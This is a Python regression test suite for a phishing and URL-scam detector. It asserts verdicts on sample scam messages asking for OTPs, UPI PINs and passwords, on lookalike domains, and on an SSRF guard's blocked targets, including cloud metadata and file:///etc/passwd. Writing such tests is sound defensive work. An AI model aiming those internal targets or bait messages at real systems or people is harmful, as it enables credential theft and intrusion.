"""Regression, Evidence-Grounding, URL-Shield & Active-Learning Test Suite for KavachNet NLP & URL Shield."""

from __future__ import annotations

import asyncio
import contextlib
import json
import shutil
import sys
import tempfile
import time
import unittest
from concurrent.futures import ThreadPoolExecutor
from pathlib import Path
from unittest import mock

from fastapi.testclient import TestClient

BACKEND_DIR = Path(__file__).resolve().parent.parent
if str(BACKEND_DIR) not in sys.path:
    sys.path.insert(0, str(BACKEND_DIR))

import main  # noqa: E402
from engines.url_engine import UrlEntropyEngine  # noqa: E402
from engines.url_reputation_engine import (  # noqa: E402
    _LIVE_META_CACHE,
    UrlReputationClient,
    inspect_live_url_metadata,
    is_safe_public_target,
    normalize_url_for_reputation,
    safe_fetch_page_title,
    url_reputation_client,
)
from engines.url_matter_classifier import (  # noqa: E402
    DATA_PATH,
    _combine_distinct_explanations,
    predict_url_matter,
    train_and_save_url_matter_model,
    train_on_url_matter_feedback,
    url_matter_classifier,
)


class NlpUrlShieldRegressionTests(unittest.TestCase):
    @classmethod
    def setUpClass(cls) -> None:
        cls.url_engine = UrlEntropyEngine(whois_timeout_sec=0.8, enable_whois=False)
        cls.client = TestClient(main.app)

    @contextlib.contextmanager
    def _isolated_url_matter_env(self):
        import engines.url_matter_classifier as umc_mod  # noqa: E402

        orig_data = umc_mod.DATA_PATH
        orig_model = umc_mod.MODEL_PATH
        orig_metrics = umc_mod.METRICS_PATH
        orig_inst_model = url_matter_classifier.model_path
        orig_load_rows = umc_mod._load_dataset_rows

        with tempfile.TemporaryDirectory() as tmp_dir:
            tmp_root = Path(tmp_dir)
            tmp_data = tmp_root / "url_matter_dataset.json"
            tmp_model = tmp_root / "url_matter_model.joblib"
            tmp_metrics = tmp_root / "url_matter_metrics.json"
            if orig_data.exists():
                shutil.copy2(orig_data, tmp_data)
            if orig_model.exists():
                shutil.copy2(orig_model, tmp_model)
            if orig_metrics.exists():
                shutil.copy2(orig_metrics, tmp_metrics)

            def _isolated_load_rows(path: Path = orig_data):
                target = tmp_data if path == orig_data else path
                return orig_load_rows(target)

            url_matter_classifier.model_path = tmp_model
            try:
                with mock.patch.multiple(
                    umc_mod,
                    DATA_PATH=tmp_data,
                    MODEL_DIR=tmp_root,
                    MODEL_PATH=tmp_model,
                    METRICS_PATH=tmp_metrics,
                    _load_dataset_rows=_isolated_load_rows,
                ):
                    url_matter_classifier.reload()
                    yield tmp_root
            finally:
                url_matter_classifier.model_path = orig_inst_model
                url_matter_classifier.reload()

    def _assert_structured_evidence(self, res: dict) -> None:
        self.assertIn("verdict", res)
        self.assertIn("url_classification", res)
        self.assertIn("scam_probability", res)
        self.assertIn("detected_trap_type", res)
        self.assertIn("evidence", res)
        self.assertIn("evidence_items", res)
        self.assertIn("detected_evidence", res)
        self.assertIn("general_risk_indicators", res)
        self.assertIn("reality_check", res)
        self.assertIn("recommended_actions", res)
        for item in res["evidence_items"]:
            self.assertIn("indicator", item)
            self.assertIn(item["status"], ("DETECTED", "NOT_DETECTED", "UNKNOWN"))
            self.assertIn("evidence", item)
            self.assertIn("explanation", item)

    def test_a_bank_credential_phishing_issue1(self) -> None:
        txt = (
            "Your bank account will be suspended today due to incomplete KYC verification. "
            "Please verify your account immediately using the link below and provide your "
            "banking credentials to avoid permanent account closure."
        )
        res = predict_url_matter(txt)
        self._assert_structured_evidence(res)
        self.assertEqual(res["verdict"], "SCAM_TRAP")
        self.assertEqual(res["url_classification"], "MALICIOUS")
        self.assertGreaterEqual(res["scam_probability"], 0.80)

        ev = res["evidence"]
        self.assertEqual(ev["credential_request"]["status"], "DETECTED")
        self.assertIn("banking credentials", ev["credential_request"]["evidence"].lower())
        self.assertEqual(ev["account_suspension"]["status"], "DETECTED")
        self.assertEqual(ev["urgency"]["status"], "DETECTED")
        self.assertEqual(ev["otp_request"]["status"], "NOT_DETECTED")
        self.assertEqual(ev["payment_demand"]["status"], "NOT_DETECTED")

        joined_expl = (res["reality_check"] + " " + " ".join(res["detected_evidence"])).lower()
        self.assertIn("banking credentials", joined_expl)
        self.assertNotIn(".apk", joined_expl)
        self.assertNotIn("shortener", joined_expl)
        self.assertNotIn("sbi", joined_expl)
        self.assertNotIn("hdfc", joined_expl)
        self.assertNotIn("qr code", joined_expl)

    def test_b_genuine_bank_statement_no_otp_hallucination_issue2(self) -> None:
        txt = (
            "Your monthly bank account statement for November 2026 is now available. "
            "Please open your bank's official mobile application and navigate to the "
            "Statements section to view or download it. Thank you for banking with us."
        )
        res = predict_url_matter(txt)
        self._assert_structured_evidence(res)
        self.assertEqual(res["verdict"], "SAFE")
        self.assertEqual(res["url_classification"], "BENIGN")
        self.assertLess(res["scam_probability"], 0.25)

        ev = res["evidence"]
        self.assertEqual(ev["credential_request"]["status"], "NOT_DETECTED")
        self.assertEqual(ev["otp_request"]["status"], "NOT_DETECTED")
        self.assertEqual(ev["upi_pin_request"]["status"], "NOT_DETECTED")
        self.assertEqual(ev["payment_demand"]["status"], "NOT_DETECTED")
        self.assertEqual(ev["safety_warning"]["status"], "NOT_DETECTED")

        joined_expl = (res["reality_check"] + " " + " ".join(res["detected_evidence"])).lower()
        self.assertIn("no specific risk indicators detected", joined_expl)
        self.assertNotIn("otp", joined_expl)
        self.assertNotIn("disclaimer", joined_expl)
        self.assertNotIn("qr", joined_expl)

    def test_c_genuine_message_with_otp_safety_warning(self) -> None:
        txt = (
            "Dear Customer, INR 12,450.00 has been credited to your HDFC Bank A/c XX4812 via NEFT. "
            "Available Bal: INR 48,920.15. HDFC Bank never asks for OTP or PIN."
        )
        res = predict_url_matter(txt)
        self._assert_structured_evidence(res)
        self.assertEqual(res["verdict"], "SAFE")
        self.assertEqual(res["url_classification"], "BENIGN")
        self.assertEqual(res["evidence"]["otp_request"]["status"], "NOT_DETECTED")
        self.assertEqual(res["evidence"]["credential_request"]["status"], "NOT_DETECTED")
        self.assertEqual(res["evidence"]["safety_warning"]["status"], "DETECTED")

    def test_d_explicit_otp_theft_request(self) -> None:
        txt = "Please share your 6-digit OTP right now to complete your refund verification."
        res = predict_url_matter(txt)
        self._assert_structured_evidence(res)
        self.assertEqual(res["verdict"], "SCAM_TRAP")
        self.assertEqual(res["url_classification"], "MALICIOUS")
        self.assertEqual(res["evidence"]["otp_request"]["status"], "DETECTED")
        self.assertEqual(res["evidence"]["upi_pin_request"]["status"], "NOT_DETECTED")
        self.assertEqual(res["evidence"]["payment_demand"]["status"], "NOT_DETECTED")
        joined = res["reality_check"].lower()
        self.assertNotIn("qr", joined)
        self.assertNotIn("loan", joined)
        self.assertNotIn("screen-sharing", joined)

    def test_e_explicit_upi_pin_request(self) -> None:
        txt = "Enter your 4-digit UPI PIN immediately on the app prompt to receive your cashback credit."
        res = predict_url_matter(txt)
        self._assert_structured_evidence(res)
        self.assertEqual(res["verdict"], "SCAM_TRAP")
        self.assertEqual(res["url_classification"], "MALICIOUS")
        self.assertEqual(res["evidence"]["upi_pin_request"]["status"], "DETECTED")
        self.assertEqual(res["evidence"]["otp_request"]["status"], "NOT_DETECTED")

    def test_f_legitimate_https_allowlist_and_login_urls(self) -> None:
        for url in ("https://www.google.com/", "https://www.google.com/accounts/login"):
            res = predict_url_matter(url)
            self._assert_structured_evidence(res)
            self.assertEqual(res["verdict"], "SAFE", msg=url)
            self.assertEqual(res["url_classification"], "BENIGN", msg=url)
            self.assertTrue(res["url_meta"]["urls_analyzed"][0]["is_official"], msg=url)
            self.assertLess(res["scam_probability"], 0.15, msg=url)

    def test_g_deceptive_lookalike_hostname_rejected_from_allowlist(self) -> None:
        url = "https://www.google.com.fake-site.example/login"
        meta = self.url_engine.analyze(url=url)
        item = meta["urls_analyzed"][0]
        self.assertFalse(item["is_official"])
        self.assertNotEqual(item["registered_domain"], "google.com")
        self.assertIn("BRAND_IMPERSONATION (GOOGLE)", item["lexical_flags"])

        res = predict_url_matter(url)
        self._assert_structured_evidence(res)
        self.assertEqual(res["verdict"], "SCAM_TRAP")
        self.assertEqual(res["url_classification"], "MALICIOUS")
        self.assertEqual(res["evidence"]["url_reputation"]["status"], "DETECTED")

    def test_h_unknown_and_http_auth_urls_never_marked_safe(self) -> None:
        # 1. Plain HTTP + verify/login path on reserved host -> SUSPICIOUS, not confirmed malicious
        r_http = predict_url_matter("http://secure-bank-login.example.com/verify-account")
        self._assert_structured_evidence(r_http)
        self.assertEqual(r_http["verdict"], "SUSPICIOUS")
        self.assertNotEqual(r_http["url_classification"], "MALICIOUS")
        self.assertNotEqual(r_http["url_classification"], "BENIGN")

        # 2. HTTPS unknown domain -> UNKNOWN (not SAFE)
        r_unk = predict_url_matter("https://unknown-merchant-portal.org/home")
        self._assert_structured_evidence(r_unk)
        self.assertEqual(r_unk["verdict"], "UNKNOWN")
        self.assertEqual(r_unk["url_classification"], "UNKNOWN")
        self.assertEqual(r_unk["evidence"]["url_reputation"]["status"], "UNKNOWN")

        # 3. HTTPS URL with login & verify path keywords alone -> UNKNOWN, not malicious
        r_kw = predict_url_matter("https://novapulse-analytics.io/login/verify-account")
        self._assert_structured_evidence(r_kw)
        self.assertEqual(r_kw["verdict"], "UNKNOWN")
        self.assertNotEqual(r_kw["url_classification"], "MALICIOUS")

    def test_i1_direct_password_request(self) -> None:
        for txt, expected_ev in (
            ("Share your banking password.", "share your banking password"),
            ("Provide your password immediately.", "provide your password"),
        ):
            res = predict_url_matter(txt)
            self._assert_structured_evidence(res)
            self.assertEqual(res["verdict"], "SCAM_TRAP", msg=txt)
            self.assertEqual(res["evidence"]["credential_request"]["status"], "DETECTED", msg=txt)
            self.assertEqual(res["evidence"]["safety_warning"]["status"], "NOT_DETECTED", msg=txt)
            self.assertIn(expected_ev, res["evidence"]["credential_request"]["evidence"].lower(), msg=txt)
            self.assertNotIn("qr", res["reality_check"].lower(), msg=txt)

    def test_i2_direct_otp_request(self) -> None:
        res = predict_url_matter("Please share your 6-digit OTP immediately.")
        self._assert_structured_evidence(res)
        self.assertEqual(res["verdict"], "SCAM_TRAP")
        self.assertEqual(res["evidence"]["credential_request"]["status"], "DETECTED")
        self.assertEqual(res["evidence"]["otp_request"]["status"], "DETECTED")
        self.assertEqual(res["evidence"]["safety_warning"]["status"], "NOT_DETECTED")
        self.assertIn("otp", res["evidence"]["otp_request"]["evidence"].lower())

    def test_i3_direct_upi_pin_request(self) -> None:
        res = predict_url_matter("Provide your 4-digit UPI PIN right now.")
        self._assert_structured_evidence(res)
        self.assertEqual(res["verdict"], "SCAM_TRAP")
        self.assertEqual(res["evidence"]["upi_pin_request"]["status"], "DETECTED")
        self.assertEqual(res["evidence"]["safety_warning"]["status"], "NOT_DETECTED")
        self.assertIn("upi pin", res["evidence"]["upi_pin_request"]["evidence"].lower())

    def test_i4_never_share_password_and_multi_item_warning(self) -> None:
        for txt in (
            "Never share your banking password.",
            "Our bank representatives will never ask you to disclose these details. Never share your OTP, UPI PIN, CVV, or banking password with anyone.",
        ):
            res = predict_url_matter(txt)
            self._assert_structured_evidence(res)
            self.assertEqual(res["verdict"], "SAFE", msg=txt)
            self.assertEqual(res["url_classification"], "BENIGN", msg=txt)
            self.assertLessEqual(res["scam_probability"], 0.14, msg=txt)
            self.assertEqual(res["evidence"]["credential_request"]["status"], "NOT_DETECTED", msg=txt)
            self.assertEqual(res["evidence"]["otp_request"]["status"], "NOT_DETECTED", msg=txt)
            self.assertEqual(res["evidence"]["upi_pin_request"]["status"], "NOT_DETECTED", msg=txt)
            self.assertEqual(res["evidence"]["safety_warning"]["status"], "DETECTED", msg=txt)
            self.assertIn("banking password", res["evidence"]["safety_warning"]["evidence"].lower(), msg=txt)

    def test_i5_never_share_otp_or_upi_pin_warning(self) -> None:
        res = predict_url_matter("Do not disclose your OTP or UPI PIN.")
        self._assert_structured_evidence(res)
        self.assertEqual(res["verdict"], "SAFE")
        self.assertEqual(res["evidence"]["credential_request"]["status"], "NOT_DETECTED")
        self.assertEqual(res["evidence"]["otp_request"]["status"], "NOT_DETECTED")
        self.assertEqual(res["evidence"]["upi_pin_request"]["status"], "NOT_DETECTED")
        self.assertEqual(res["evidence"]["safety_warning"]["status"], "DETECTED")
        self.assertIn("otp or upi pin", res["evidence"]["safety_warning"]["evidence"].lower())

    def test_i6_bank_will_never_ask_for_password_or_credentials(self) -> None:
        for txt in (
            "Our bank will never ask for your password.",
            "Our bank will never ask for your credentials.",
        ):
            res = predict_url_matter(txt)
            self._assert_structured_evidence(res)
            self.assertEqual(res["verdict"], "SAFE", msg=txt)
            self.assertEqual(res["evidence"]["credential_request"]["status"], "NOT_DETECTED", msg=txt)
            self.assertEqual(res["evidence"]["safety_warning"]["status"], "DETECTED", msg=txt)
            self.assertLessEqual(res["scam_probability"], 0.14, msg=txt)

    def test_i7_quoted_report_of_caller_requesting_otp(self) -> None:
        res = predict_url_matter("The caller asked me to share my OTP.")
        self._assert_structured_evidence(res)
        self.assertEqual(res["verdict"], "SCAM_TRAP")
        self.assertEqual(res["evidence"]["credential_request"]["status"], "DETECTED")
        self.assertEqual(res["evidence"]["otp_request"]["status"], "DETECTED")
        self.assertEqual(res["evidence"]["safety_warning"]["status"], "NOT_DETECTED")
        self.assertIn("asked me to share my otp", res["evidence"]["credential_request"]["evidence"].lower())

    def test_i8_ambiguous_password_mention_returns_unknown(self) -> None:
        res = predict_url_matter("Password settings were updated in account preferences.")
        self._assert_structured_evidence(res)
        self.assertEqual(res["verdict"], "UNKNOWN")
        self.assertEqual(res["evidence"]["credential_request"]["status"], "UNKNOWN")
        self.assertEqual(res["evidence"]["safety_warning"]["status"], "NOT_DETECTED")
        self.assertIn("password", res["evidence"]["credential_request"]["evidence"].lower())
        self.assertNotIn("malicious", res["reality_check"].lower())

        res_otp = predict_url_matter("Your OTP is important")
        self._assert_structured_evidence(res_otp)
        self.assertEqual(res_otp["verdict"], "UNKNOWN")
        self.assertEqual(res_otp["evidence"]["otp_request"]["status"], "UNKNOWN")
        self.assertEqual(res_otp["evidence"]["credential_request"]["status"], "UNKNOWN")

    def test_i9_reply_with_current_otp_and_banking_password(self) -> None:
        txt = "Reply to this message with your current OTP and banking password immediately."
        res = predict_url_matter(txt)
        self._assert_structured_evidence(res)
        self.assertEqual(res["verdict"], "SCAM_TRAP")
        self.assertEqual(res["url_classification"], "MALICIOUS")
        self.assertEqual(res["evidence"]["credential_request"]["status"], "DETECTED")
        self.assertEqual(res["evidence"]["otp_request"]["status"], "DETECTED")
        self.assertEqual(res["evidence"]["urgency"]["status"], "DETECTED")
        self.assertEqual(res["evidence"]["safety_warning"]["status"], "NOT_DETECTED")
        self.assertIn("otp", res["evidence"]["otp_request"]["evidence"].lower())
        self.assertIn("banking password", res["evidence"]["credential_request"]["evidence"].lower())

    def test_i10_explicit_action_credential_variants(self) -> None:
        for txt, expected_key in (
            ("Enter your banking credentials to continue.", "credential_request"),
            ("Send your UPI PIN to confirm credit.", "upi_pin_request"),
        ):
            res = predict_url_matter(txt)
            self._assert_structured_evidence(res)
            self.assertEqual(res["verdict"], "SCAM_TRAP", msg=txt)
            self.assertEqual(res["evidence"][expected_key]["status"], "DETECTED", msg=txt)
            self.assertEqual(res["evidence"]["credential_request"]["status"], "DETECTED", msg=txt)

    def test_i11_mixed_safety_disclaimer_plus_explicit_request_not_suppressed(self) -> None:
        txt = (
            "Our bank will never ask for your password. "
            "Reply to this message with your current OTP and banking password immediately."
        )
        res = predict_url_matter(txt)
        self._assert_structured_evidence(res)
        self.assertEqual(res["verdict"], "SCAM_TRAP")
        self.assertEqual(res["url_classification"], "MALICIOUS")
        self.assertEqual(res["evidence"]["safety_warning"]["status"], "DETECTED")
        self.assertEqual(res["evidence"]["credential_request"]["status"], "DETECTED")
        self.assertEqual(res["evidence"]["otp_request"]["status"], "DETECTED")
        self.assertGreaterEqual(res["scam_probability"], 0.84)

    def test_i12_explicit_request_overrides_unknown_mention(self) -> None:
        txt = "Your OTP policy changed. Reply to this message with your current OTP immediately."
        res = predict_url_matter(txt)
        self._assert_structured_evidence(res)
        self.assertEqual(res["verdict"], "SCAM_TRAP")
        self.assertEqual(res["evidence"]["otp_request"]["status"], "DETECTED")
        self.assertEqual(res["evidence"]["credential_request"]["status"], "DETECTED")

    def test_fastapi_endpoints_and_metrics(self) -> None:
        health = self.client.get("/api/health")
        self.assertEqual(health.status_code, 200)
        self.assertEqual(health.json()["status"], "active")

        stats = self.client.get("/api/ml/url-matter-stats")
        self.assertEqual(stats.status_code, 200)
        st = stats.json()
        self.assertGreaterEqual(st["total_samples"], 200)
        self.assertIsNotNone(st.get("heldout_evaluation"))
        self.assertEqual(st["heldout_evaluation"]["leakage_overlap_count"], 0)

        scan = self.client.post(
            "/api/scan/url-matter",
            json={"text": "https://www.google.com/accounts/login", "url": ""},
        )
        self.assertEqual(scan.status_code, 200)
        body = scan.json()
        self.assertEqual(body["ui_verdict"], "SAFE")
        self.assertFalse(body["is_fallback"])
        self.assertIn("evidence_items", body)

    def test_active_learning_feedback_retrains_and_persists(self) -> None:
        sample = "https://regression-unit-test-probe-portal.example/portal-alpha-check"
        with self._isolated_url_matter_env():
            train_res = train_on_url_matter_feedback(
                text=sample, label=1, trap_type="lookalike_redirect_phishing"
            )
            self.assertEqual(train_res["status"], "retrained")
            after = predict_url_matter(sample)
            self.assertEqual(after["verdict"], "SCAM_TRAP")
            self.assertGreaterEqual(after["scam_probability"], 0.85)

    def test_j1_ats_hosted_subdomain_not_brand_impersonation(self) -> None:
        url = "https://paypal.eightfold.ai/careers/job/123456"
        meta = self.url_engine.analyze(url=url)
        self.assertEqual(meta["urls_analyzed"][0]["reputation"], "ATS_HOSTED_PORTAL")
        self.assertEqual(meta["urls_analyzed"][0]["url_classification"], "UNKNOWN")
        self.assertIn("ATS_HOSTED_PORTAL", meta["lexical_flags"])
        self.assertIn("VERIFICATION_NEEDED", meta["lexical_flags"])
        self.assertFalse(any(f.startswith("BRAND_IMPERSONATION") for f in meta["lexical_flags"]))

        res = predict_url_matter(url=url)
        self._assert_structured_evidence(res)
        self.assertNotEqual(res["verdict"], "SCAM_TRAP")
        self.assertEqual(res["review_status"], "NEEDS_VERIFICATION")
        self.assertFalse(any(f.startswith("BRAND_IMPERSONATION") for f in res["extracted_urls"][0]["lexical_flags"]))

    def test_j2_ats_url_with_phishing_intent_still_critical(self) -> None:
        txt = (
            "Your PayPal hiring portal will be blocked today. Reply with your OTP and "
            "banking password at https://paypal.eightfold.ai/verify immediately."
        )
        res = predict_url_matter(text=txt)
        self._assert_structured_evidence(res)
        self.assertEqual(res["verdict"], "SCAM_TRAP")
        self.assertEqual(res["evidence"]["otp_request"]["status"], "DETECTED")
        self.assertEqual(res["evidence"]["credential_request"]["status"], "DETECTED")

    def test_j3_official_whatsapp_channel_link_context(self) -> None:
        url = "https://whatsapp.com/channel/0029VaXYZ12345"
        meta = self.url_engine.analyze(url=url)
        item = meta["urls_analyzed"][0]
        self.assertEqual(item["reputation"], "OFFICIAL_PLATFORM_LINK")
        self.assertIn("OFFICIAL_PLATFORM_LINK", item["lexical_flags"])
        self.assertNotIn("INSUFFICIENT_REPUTATION_DATA", item["lexical_flags"])
        self.assertIn("Channel/invite link", item["context_note"])

    def test_j4_evidence_deduplication_on_repeated_urls_and_flags(self) -> None:
        txt = (
            "Check opening at https://paypal.eightfold.ai/careers and "
            "updates at https://paypal.eightfold.ai/careers and https://whatsapp.com/channel/0029VaXYZ"
        )
        res = predict_url_matter(text=txt)
        self._assert_structured_evidence(res)
        ev_norm = [" ".join(line.split()).lower() for line in res["detected_evidence"]]
        gen_norm = [" ".join(line.split()).lower() for line in res["general_risk_indicators"]]
        self.assertEqual(len(ev_norm), len(set(ev_norm)), "detected_evidence contains duplicate lines")
        self.assertEqual(len(gen_norm), len(set(gen_norm)), "general_risk_indicators contains duplicate lines")

    def test_j5_score_to_audit_alignment_zero_risk_indicators(self) -> None:
        txt = (
            "PayPal Software Engineer Internship opening. Apply via https://paypal.eightfold.ai/careers/job/8812 "
            "and follow updates on https://whatsapp.com/channel/0029VaTestChannel."
        )
        res = predict_url_matter(text=txt)
        self._assert_structured_evidence(res)
        for key in (
            "credential_request",
            "otp_request",
            "upi_pin_request",
            "account_suspension",
            "urgency",
            "payment_demand",
        ):
            self.assertEqual(res["evidence"][key]["status"], "NOT_DETECTED")
        self.assertNotEqual(res["verdict"], "SCAM_TRAP")
        self.assertLess(res["scam_probability"], 0.65)
        self.assertEqual(res["review_status"], "NEEDS_VERIFICATION")
        self.assertIn("verification", (res["reality_check"] + " " + " ".join(res["general_risk_indicators"])).lower())

    def test_k1_konfhub_event_platform_and_utm_stripping(self) -> None:
        raw_url = "https://konfhub.com/ai-workshop?utm_source=whatsapp&utm_medium=group&fbclid=fb123&session=2026"
        norm = normalize_url_for_reputation(raw_url, registered_domain="konfhub.com")
        self.assertEqual(norm["normalized_url"], "https://konfhub.com/ai-workshop?session=2026")
        self.assertEqual(
            set(norm["query_audit"]["stripped_tracking_params"]),
            {"utm_source", "utm_medium", "fbclid"},
        )

        meta = self.url_engine.analyze(url=raw_url)
        item = meta["urls_analyzed"][0]
        self.assertEqual(item["reputation"], "KNOWN_EVENT_PLATFORM")
        self.assertIn("KNOWN_EVENT_PLATFORM", item["lexical_flags"])
        self.assertIn("LISTING_VERIFICATION_NEEDED", item["lexical_flags"])
        self.assertNotIn("INSUFFICIENT_REPUTATION_DATA", item["lexical_flags"])
        self.assertTrue(item.get("reputation_sources"))

        res = predict_url_matter(url=raw_url)
        self._assert_structured_evidence(res)
        self.assertLess(res["scam_probability"], 0.21)
        self.assertEqual(res["extracted_urls"][0]["normalized_url"], "https://konfhub.com/ai-workshop?session=2026")
        self.assertIn("reputation_sources", res)

    def test_k2_reputation_cache_hit_and_single_flight(self) -> None:
        provider_calls = {"count": 0}

        async def mock_tier2(_norm: dict) -> dict:
            provider_calls["count"] += 1
            await asyncio.sleep(0.05)
            return {
                "source": "mock_safe_browsing",
                "tier": 2,
                "status": "CLEAN",
                "match": False,
                "cached": False,
                "latency_ms": 50.0,
                "note": "Clean mock lookup.",
            }

        client = UrlReputationClient(
            ttl_sec=60.0,
            cache_db_path=":memory:",
            enable_remote=True,
            custom_tier2_providers=[mock_tier2],
            custom_tier3_providers=[],
        )

        # Concurrent single-flight lookups with same underlying canonical URL (different utm_source)
        with ThreadPoolExecutor(max_workers=2) as pool:
            f1 = pool.submit(
                client.lookup_sync,
                "https://konfhub.com/builders-day?utm_source=a",
                {"registered_domain": "konfhub.com"},
            )
            f2 = pool.submit(
                client.lookup_sync,
                "https://konfhub.com/builders-day?utm_source=b",
                {"registered_domain": "konfhub.com"},
            )
            r1, r2 = f1.result(timeout=3.0), f2.result(timeout=3.0)

        self.assertEqual(provider_calls["count"], 1)
        self.assertTrue(r1["cached"] is False or r2["cached"] is False)
        self.assertTrue(r1["cached"] is True or r2["cached"] is True)

        # Subsequent lookup with gclid stripped hits TTL cache directly
        r3 = client.lookup_sync(
            "https://konfhub.com/builders-day?gclid=xyz999",
            {"registered_domain": "konfhub.com"},
        )
        self.assertEqual(provider_calls["count"], 1)
        self.assertTrue(r3["cached"])
        self.assertTrue(all(src["cached"] for src in r3["reputation_sources"]))

    def test_k3_timeout_and_offline_graceful_fallback(self) -> None:
        async def slow_provider(_norm: dict) -> dict:
            await asyncio.sleep(3.0)
            return {"source": "slow", "tier": 2, "status": "CLEAN", "match": False, "cached": False, "latency_ms": 3000.0, "note": ""}

        slow_client = UrlReputationClient(
            cache_db_path=":memory:",
            per_source_timeout_sec=0.15,
            overall_timeout_sec=0.25,
            enable_remote=True,
            custom_tier2_providers=[slow_provider],
            custom_tier3_providers=[],
        )
        t0 = time.perf_counter()
        res_timeout = slow_client.lookup_sync(
            "https://unknown-slow-check.example/path",
            {"registered_domain": "unknown-slow-check.example"},
        )
        elapsed = time.perf_counter() - t0
        self.assertLess(elapsed, 0.8)
        self.assertFalse(res_timeout["threat_intel_hit"])
        self.assertTrue(any(src["status"] == "TIMEOUT" for src in res_timeout["reputation_sources"]))

        offline_client = UrlReputationClient(cache_db_path=":memory:", enable_remote=False)
        res_offline = offline_client.lookup_sync(
            "https://konfhub.com/test", {"registered_domain": "konfhub.com"}
        )
        self.assertTrue(
            any(src["status"] == "OFFLINE_OR_DISABLED" for src in res_offline["reputation_sources"])
        )

    def test_k4_threat_intel_hit_overrides_known_platform(self) -> None:
        async def malicious_hit_provider(_norm: dict) -> dict:
            return {
                "source": "google_safe_browsing",
                "tier": 2,
                "status": "MALICIOUS",
                "match": True,
                "cached": False,
                "latency_ms": 12.0,
                "note": "Safe Browsing matched SOCIAL_ENGINEERING.",
            }

        client = UrlReputationClient(
            cache_db_path=":memory:",
            enable_remote=True,
            custom_tier2_providers=[malicious_hit_provider],
            custom_tier3_providers=[],
        )
        eng = UrlEntropyEngine(
            whois_timeout_sec=0.5, enable_whois=False, enable_reputation=True, reputation_client=client
        )
        meta = eng.analyze(url="https://konfhub.com/malicious-phish-listing?utm_source=sms")
        item = meta["urls_analyzed"][0]
        self.assertEqual(item["url_classification"], "MALICIOUS")
        self.assertEqual(item["reputation"], "THREAT_INTEL_MALICIOUS")
        self.assertGreaterEqual(item["risk_score"], 90.0)
        self.assertIn("THREAT_INTEL_HIT (google_safe_browsing)", item["lexical_flags"])

        with mock.patch.object(url_matter_classifier, "url_engine", eng):
            clf_res = predict_url_matter(url="https://konfhub.com/malicious-phish-listing?utm_source=sms")
        self.assertEqual(clf_res["verdict"], "SCAM_TRAP")
        self.assertGreaterEqual(clf_res["scam_probability"], 0.90)

    def test_l1_ats_job_portal_destination_preview_and_recommendations(self) -> None:
        url = "https://philips.wd3.myworkdayjobs.com/jobs-and-careers/job/Bengaluru/Intern"
        with mock.patch.dict("os.environ", {"KAVACHNET_DISABLE_LIVE_METADATA": "1"}):
            res = predict_url_matter(url=url)
        self.assertEqual(res["verdict"], "VERIFY_FIRST")
        self.assertEqual(res["detected_trap_type"], "verified_ats_job_link")
        self.assertTrue(0.12 <= res["scam_probability"] <= 0.20)
        self.assertTrue(res["extracted_urls"])
        preview = res["extracted_urls"][0].get("destination_preview")
        self.assertIsNotNone(preview)
        self.assertEqual(preview["category"], "OFFICIAL_JOB_PORTAL")
        self.assertEqual(preview["open_safety"], "VERIFY_FIRST")
        self.assertEqual(preview["source"], "HOST_PATH_RULE")
        self.assertIn("Philips", preview["summary"])
        self.assertIn("Workday", preview["summary"])
        self.assertNotIn(
            "BRAND_IMPERSONATION",
            " ".join(res["extracted_urls"][0].get("lexical_flags", [])),
        )
        self.assertTrue(2 <= len(res.get("recommendations", [])) <= 3)

    def test_l2_event_platform_destination_preview_and_recommendations(self) -> None:
        res = predict_url_matter(url="https://konfhub.com/genai-hackathon-2026?utm_source=whatsapp")
        preview = res["extracted_urls"][0]["destination_preview"]
        self.assertEqual(preview["category"], "EVENT_PLATFORM")
        self.assertEqual(preview["open_safety"], "VERIFY_FIRST")
        self.assertEqual(preview["source"], "HOST_PATH_RULE")
        self.assertIn("KonfHub", preview["summary"])
        recs_joined = " ".join(res.get("recommendations", [])).lower()
        self.assertTrue("organizer" in recs_joined or "registration" in recs_joined)

    def test_l3_whatsapp_channel_chat_invite_preview_and_recommendations(self) -> None:
        res = predict_url_matter(url="https://whatsapp.com/channel/0029VaXYZ12345")
        preview = res["extracted_urls"][0]["destination_preview"]
        self.assertEqual(preview["category"], "CHAT_INVITE")
        self.assertEqual(preview["open_safety"], "VERIFY_FIRST")
        self.assertEqual(preview["source"], "HOST_PATH_RULE")
        self.assertIn("verify the sender", preview["summary"].lower())
        recs_joined = " ".join(res.get("recommendations", [])).lower()
        self.assertTrue("invite" in recs_joined or "joining" in recs_joined)

    def test_l4_high_risk_phishing_destination_preview_do_not_open(self) -> None:
        res = predict_url_matter(
            text="Your SBI account will be blocked. Verify now at http://sbi-yono-kyc88.xyz/login"
        )
        preview = res["extracted_urls"][0]["destination_preview"]
        self.assertEqual(preview["category"], "SUSPICIOUS_LINK")
        self.assertEqual(preview["open_safety"], "DO_NOT_OPEN")
        recs_joined = " ".join(res.get("recommendations", [])).lower()
        self.assertTrue("do not open" in recs_joined or "do not" in recs_joined)

    def test_l5_ssrf_guard_blocks_internal_targets_and_caps_preview_read(self) -> None:
        for dangerous in (
            "http://127.0.0.1:8001/admin",
            "http://169.254.169.254/latest/meta-data",
            "http://10.0.0.1/internal",
            "http://localhost:5173/",
            "file:///etc/passwd",
        ):
            allowed, _reason = is_safe_public_target(dangerous)
            self.assertFalse(allowed, f"SSRF guard failed to block {dangerous}")

        # Ensure safe_fetch_page_title never fetches blocked targets even when enabled
        with mock.patch.dict(
            "os.environ",
            {"KAVACHNET_ENABLE_LIVE_PREVIEW": "1", "KAVACHNET_DISABLE_REMOTE_REPUTATION": "0"},
        ):
            self.assertIsNone(safe_fetch_page_title("http://127.0.0.1:8001/admin"))
            self.assertIsNone(safe_fetch_page_title("http://169.254.169.254/latest/meta-data"))

    def test_l6_philips_workday_data_engineering_intern_calibration(self) -> None:
        msg = (
            "Philips is hiring for Data Engineering Intern (Batches: 2026 / 2027). "
            "Apply on official portal: https://philips.wd3.myworkdayjobs.com/jobs-and-careers/job/Bengaluru/Data-Engineering-Intern_12345"
        )
        resp = self.client.post("/api/scan/url-matter", json={"text": msg, "url": ""})
        self.assertEqual(resp.status_code, 200)
        body = resp.json()
        self._assert_structured_evidence(body)

        self.assertEqual(body["verdict"], "VERIFY_FIRST")
        self.assertEqual(body["ui_verdict"], "VERIFY_FIRST")
        self.assertEqual(body["risk_level"], "LOW_RISK")
        self.assertEqual(body["detected_trap_type"], "verified_ats_job_link")
        self.assertTrue(12.0 <= float(body["risk_score"]) <= 20.0, msg=f"Got {body['risk_score']}")
        self.assertEqual(
            body["summary"],
